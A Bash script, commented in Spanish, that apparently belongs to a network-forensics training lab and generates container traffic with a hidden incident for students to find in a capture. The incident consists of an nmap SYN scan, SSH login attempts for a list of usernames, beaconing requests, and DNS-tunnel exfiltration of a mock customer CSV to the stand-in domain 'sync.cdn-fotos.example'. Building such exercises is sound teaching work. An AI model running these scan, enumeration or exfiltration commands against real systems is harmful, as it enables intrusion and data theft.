#!/usr/bin/env bash
# Genera un minuto de tráfico de la oficina con un incidente dentro. No mires el código
# hasta terminar el ejercicio: la gracia es encontrarlo en la captura.
# Uso: bash exercises/12-analisis-trafico/trafico.sh   (y en seguida, la captura de 60 s)
set -euo pipefail
fondo() { podman exec -d "rl-$1" sh -c "$2" >/dev/null; }

# Lo normal: pc1 navega por el proxy y pc3 resuelve nombres
fondo pc1 'for s in 3 11 6 14 4 9 2; do curl -s -o /dev/null -x http://10.10.1.254:3128 http://www.ejemplo.org/; sleep $s; done'
fondo pc3 'for i in 1 2 3 4 5 6; do dig +short www.ejemplo.org >/dev/null; sleep 9; done'

# Lo que no es normal
fondo atacante 'sleep 6; nmap -sS -T4 -p 1-1000 -n -Pn 198.51.100.2 >/dev/null 2>&1'
fondo pc3 'sleep 15; for u in admin root ana soporte backup oracle test usuario operador web pruebas sistemas contabilidad redes jefe; do ssh -n -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=2 "$u@10.10.2.10" true 2>/dev/null; done'
fondo pc2 'sleep 2; for i in $(seq 1 11); do curl -s -o /dev/null -A "Mozilla/5.0" -x http://10.10.1.254:3128 "http://www.ejemplo.org/api/v2/ping?h=pc2"; sleep 5; done'
fondo pc2 'sleep 28; printf "%s\n" "folio,nombre,telefono" "1,Laura Mendez,555-0101" "2,Pedro Ruiz,555-0102" "3,Ana Torres,555-0103" "4,Marta Olvera,555-0104" > /tmp/clientes.csv; n=0; { od -An -tx1 /tmp/clientes.csv | tr -d " \n" | fold -w 50; echo; } | while read -r trozo; do n=$((n+1)); dig @10.10.1.254 +short +time=1 +tries=1 TXT "$n.$trozo.sync.cdn-fotos.example" >/dev/null; sleep 0.3; done'
echo "✔ tráfico en marcha durante un minuto: captura ya"
